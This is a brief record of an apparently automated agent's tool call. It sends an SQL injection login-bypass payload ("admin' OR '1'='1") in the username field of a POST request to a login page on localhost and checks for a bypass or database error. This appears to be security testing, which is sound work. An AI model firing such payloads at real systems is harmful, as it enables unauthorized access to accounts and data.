# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check for login bypass or DB error","directly_call_identifier":"sqli_payload_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1\u0026password=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"}}
```

